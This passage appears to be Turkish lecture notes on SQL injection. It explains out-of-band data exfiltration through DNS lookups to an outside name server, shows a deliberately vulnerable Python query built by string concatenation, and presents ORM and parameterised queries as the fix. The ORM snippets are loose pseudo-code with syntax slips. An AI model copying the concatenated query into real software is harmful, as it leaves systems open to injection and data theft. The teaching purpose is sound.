DNS haricindekilerin internete çıkışı yoktur. Samba protokolü dışarı çıkamaz. Çıkabilen tek kişi DNS server’dır ve dışarı çıkıp DNS talebini sorabilir. Biz gidip işletim sistemine mdisec.com’u getir dediğinde veritabanı işletim sisteminden bu kaynağı ister. Veritabanı kendi üzerinde ayarlanmış olan DNS sunucusuna sorar, o da dışarı çıkar internette dolaşır. Root DNS’leri dolaşır ve Name Server’a gider. Sen de orada çıkartmak istediğin veriyi görürsün. 

# DEFANS KISMI 

bizim kodumuz nasıldı? 

```python
id = request.get('id')

query = "SELECT * FROM haberler WHERE id="+id

db.execute(query)

print("selam")
```
## ORM (Objet Relational Mapping)
ORM arkada sql sorgusu üretiyor ama bizim yazdığımız gibi değil de placeholder kullanarak yapıyor. Inputları parametrelendirmemiz gerekiyor. 

```python
class Haberler(Table):
	id = db.aut() #auto increment, aritmatik artıyor

Haberler.filter(id).get() #SQL sorgusu artık yazmıyoruz, bir programlama dili yazıyoruz.

```

```sql
SELECT * FROM haberler WHERE id :id 
```

Senin datalarının data olarak kalması gerekiyor, sorgu olarak iş görmeye başlarsa sqli ortaya çıkıyor. Payload’ların semantic analizi geçemiyor olması gerekiyor.



